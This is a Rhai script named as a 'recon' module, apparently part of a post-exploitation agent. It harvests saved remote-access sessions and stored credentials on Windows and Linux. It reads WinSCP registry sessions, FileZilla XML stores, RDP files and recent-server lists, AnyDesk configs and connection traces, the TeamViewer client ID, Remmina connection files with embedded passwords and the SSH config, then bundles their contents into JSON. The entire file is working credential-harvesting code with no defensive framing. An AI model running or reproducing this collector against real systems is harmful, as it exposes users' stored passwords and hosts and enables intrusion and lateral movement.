// recon_remoteaccess.rhai - remote-access tool saved-session collector.
//
// WinSCP: HKCU\Software\Martin Prikryl\WinSCP 2\Sessions subkeys
// (host/user names; passwords are encrypted blobs - listed, not
// decrypted by the current native set).
// FileZilla: %APPDATA%\FileZilla\sitemanager.xml + recentservers.xml
// (plaintext XML - contents inlined, they are small).
// RDP: Default.rdp / *.rdp under Documents, plus
// HKCU\Software\Microsoft\Terminal Server Client\Default|Servers.
// AnyDesk: %APPDATA%\AnyDesk\system.conf / service.conf (client id).
// TeamViewer: HKLM\SOFTWARE\TeamViewer ClientID + %APPDATA%\TeamViewer dir.
// Linux: ~/.config/FileZilla, Remmina (.remmina files embed passwords),
// Vinagre keyring hints, ~/.ssh/config host aliases.
//
// Output: {"remote_access": {"entries": [...], "count": n, "errors": [...]}}.

fn json_escape(s) {
    let out = "";
    for c in s {
        if c == '\\' { out += "\\\\"; }
        else if c == '"' { out += "\\\""; }
        else if c == '\n' { out += "\\n"; }
        else if c == '\r' { out += "\\r"; }
        else if c == '\t' { out += "\\t"; }
        else { out += c; }
    }
    out
}

fn entry_json(tool, kind, name, detail) {
    "{\"tool\":\"" + json_escape(tool) + "\""
        + ",\"kind\":\"" + json_escape(kind) + "\""
        + ",\"name\":\"" + json_escape(name) + "\""
        + ",\"detail\":\"" + json_escape(detail) + "\"}"
}

let is_win = internal_env("OS") == "Windows_NT";
let sep = if is_win { "\\" } else { "/" };
let entries = "";
let count = 0;
let errors = "";
let inline_cap = 64 * 1024;

if is_win {
    // ── WinSCP saved sessions (registry) ────────────────────────────────
    let winscp_key = "Software\\Martin Prikryl\\WinSCP 2\\Sessions";
    let subs = internal_reg_enum_keys("HKCU", winscp_key);
    if subs.starts_with("Error") {
        if errors.len() > 0 { errors += ","; }
        errors += "\"winscp: no saved sessions\"";
    } else {
        let i = 0;
        loop {
            let sname = internal_json_get(subs, i.to_string());
            if sname == "null" { break; }
            i += 1;
            let host = internal_reg_read("HKCU", winscp_key + "\\" + sname, "HostName");
            let user = internal_reg_read("HKCU", winscp_key + "\\" + sname, "UserName");
            let detail = "host=" + (if host.starts_with("Error") { "" } else { host })
                + " user=" + (if user.starts_with("Error") { "" } else { user });
            if entries.len() > 0 { entries += ","; }
            entries += entry_json("winscp", "session", sname, detail);
            count += 1;
        }
    }

    // ── FileZilla XML stores (plaintext) ────────────────────────────────
    let fz_dir = internal_env("APPDATA") + "\\FileZilla";
    let fz_files = ["sitemanager.xml", "recentservers.xml"];
    for f in fz_files {
        let p = fz_dir + sep + f;
        if internal_exists(p) != "true" { continue; }
        let size = parse_int(internal_file_size(p));
        let body = "";
        if size > 0 && size <= inline_cap {
            let b = internal_read(p);
            if !b.starts_with("Error") { body = b; }
        }
        if entries.len() > 0 { entries += ","; }
        entries += entry_json("filezilla", "xml-store", p, body);
        count += 1;
    }

    // ── RDP saved connections ───────────────────────────────────────────
    let docs = internal_env("USERPROFILE") + "\\Documents";
    let rdp_candidates = [docs + "\\Default.rdp", internal_env("USERPROFILE") + "\\Default.rdp"];
    for p in rdp_candidates {
        if internal_exists(p) != "true" { continue; }
        let size = parse_int(internal_file_size(p));
        let body = "";
        if size > 0 && size <= inline_cap {
            let b = internal_read(p);
            if !b.starts_with("Error") { body = b; }
        }
        if entries.len() > 0 { entries += ","; }
        entries += entry_json("rdp", "rdp-file", p, body);
        count += 1;
    }
    // Recent RDP targets from the Terminal Server Client hives.
    let tsc_keys = [
        "Software\\Microsoft\\Terminal Server Client\\Default",
        "Software\\Microsoft\\Terminal Server Client\\Servers"
    ];
    for tk in tsc_keys {
        let vals = internal_reg_enum_values("HKCU", tk);
        if vals.starts_with("Error") { continue; }
        let i = 0;
        loop {
            let vname = internal_json_get(vals, i.to_string() + ".name");
            if vname == "null" { break; }
            let vdata = internal_json_get(vals, i.to_string() + ".data");
            i += 1;
            if entries.len() > 0 { entries += ","; }
            entries += entry_json("rdp", "mru", vname, vdata);
            count += 1;
        }
        let subs2 = internal_reg_enum_keys("HKCU", tk);
        if subs2.starts_with("Error") { continue; }
        let j = 0;
        loop {
            let sname = internal_json_get(subs2, j.to_string());
            if sname == "null" { break; }
            j += 1;
            if entries.len() > 0 { entries += ","; }
            entries += entry_json("rdp", "server-hint", sname, "");
            count += 1;
        }
    }

    // ── AnyDesk ─────────────────────────────────────────────────────────
    let ad_dir = internal_env("APPDATA") + "\\AnyDesk";
    let ad_files = ["system.conf", "service.conf", "connection_trace.txt"];
    for f in ad_files {
        let p = ad_dir + sep + f;
        if internal_exists(p) != "true" { continue; }
        let size = parse_int(internal_file_size(p));
        let body = "";
        if size > 0 && size <= inline_cap {
            let b = internal_read(p);
            if !b.starts_with("Error") { body = b; }
        }
        if entries.len() > 0 { entries += ","; }
        entries += entry_json("anydesk", "config", p, body);
        count += 1;
    }

    // ── TeamViewer client id (registry) + config dir ────────────────────
    let tv_id = internal_reg_read("HKLM", "SOFTWARE\\TeamViewer", "ClientID");
    if tv_id.starts_with("Error") {
        let tv_id2 = internal_reg_read("HKLM", "SOFTWARE\\WOW6432Node\\TeamViewer", "ClientID");
        if !tv_id2.starts_with("Error") {
            if entries.len() > 0 { entries += ","; }
            entries += entry_json("teamviewer", "client-id", "HKLM\\\\WOW6432Node\\\\TeamViewer", tv_id2);
            count += 1;
        }
    } else {
        if entries.len() > 0 { entries += ","; }
        entries += entry_json("teamviewer", "client-id", "HKLM\\\\TeamViewer", tv_id);
        count += 1;
    }
} else {
    let home = internal_env("HOME");

    // ── FileZilla (Linux config root) ───────────────────────────────────
    let fz_dir = home + "/.config/filezilla";
    let fz_files = ["sitemanager.xml", "recentservers.xml"];
    for f in fz_files {
        let p = fz_dir + "/" + f;
        if internal_exists(p) != "true" { continue; }
        let size = parse_int(internal_file_size(p));
        let body = "";
        if size > 0 && size <= inline_cap {
            let b = internal_read(p);
            if !b.starts_with("Error") { body = b; }
        }
        if entries.len() > 0 { entries += ","; }
        entries += entry_json("filezilla", "xml-store", p, body);
        count += 1;
    }

    // ── Remmina connection files (embed passwords) ──────────────────────
    let rem_dirs = [home + "/.local/share/remmina", home + "/.remmina"];
    for rd in rem_dirs {
        let listing = internal_ls(rd);
        if internal_json_get(listing, "error") != "null" { continue; }
        let i = 0;
        loop {
            let name = internal_json_get(listing, i.to_string() + ".name");
            if name == "null" { break; }
            let is_dir = internal_json_get(listing, i.to_string() + ".is_dir") == "true";
            i += 1;
            if is_dir || !name.to_lower().ends_with(".remmina") { continue; }
            let p = rd + "/" + name;
            let body = internal_read(p);
            if body.starts_with("Error") { body = ""; }
            if entries.len() > 0 { entries += ","; }
            entries += entry_json("remmina", "connection", p, body);
            count += 1;
        }
    }

    // ── ssh config host aliases ─────────────────────────────────────────
    let ssh_cfg = home + "/.ssh/config";
    if internal_exists(ssh_cfg) == "true" {
        let body = internal_read(ssh_cfg);
        if !body.starts_with("Error") {
            if entries.len() > 0 { entries += ","; }
            entries += entry_json("ssh", "config", ssh_cfg, body);
            count += 1;
        }
    }
}

if count == 0 {
    errors = "\"no remote-access artifacts found\"";
}

return "{\"remote_access\":{\"count\":" + count
    + ",\"entries\":[" + entries + "]"
    + ",\"errors\":[" + errors + "]}}";
